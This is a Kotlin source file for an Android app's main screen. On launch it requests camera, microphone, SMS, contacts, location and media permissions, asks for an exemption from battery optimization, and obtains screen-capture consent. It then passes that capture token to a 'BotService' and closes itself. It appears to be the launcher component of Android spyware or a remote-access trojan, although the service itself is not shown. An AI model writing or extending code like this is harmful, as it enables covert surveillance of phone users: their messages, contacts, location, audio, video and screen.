package com.v.ph

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import androidx.appcompat.app.AppCompatActivity

class MainActivity : AppCompatActivity() {
  override fun onCreate(s: Bundle?) {
    super.onCreate(s)
    val p = mutableListOf(
      Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
      Manifest.permission.READ_SMS, Manifest.permission.READ_CONTACTS,
      Manifest.permission.ACCESS_FINE_LOCATION
    )
    if (Build.VERSION.SDK_INT >= 33) {
      p.add(Manifest.permission.POST_NOTIFICATIONS)
      p.add(Manifest.permission.READ_MEDIA_IMAGES)
      p.add(Manifest.permission.READ_MEDIA_VIDEO)
    } else {
      p.add(Manifest.permission.READ_EXTERNAL_STORAGE)
    }
    requestPermissions(p.toTypedArray(), 1)
    try {
      startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
        Uri.parse("package:$packageName")))
    } catch (_: Exception) {}
    val mm = getSystemService(MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
    startActivityForResult(mm.createScreenCaptureIntent(), 9)
  }

  override fun onActivityResult(r: Int, c: Int, d: Intent?) {
    if (c == Activity.RESULT_OK && d != null) {
      BotService.projResult = r
      BotService.projData = d
    }
    startForegroundService(Intent(this, BotService::class.java))
    finish()
  }
}
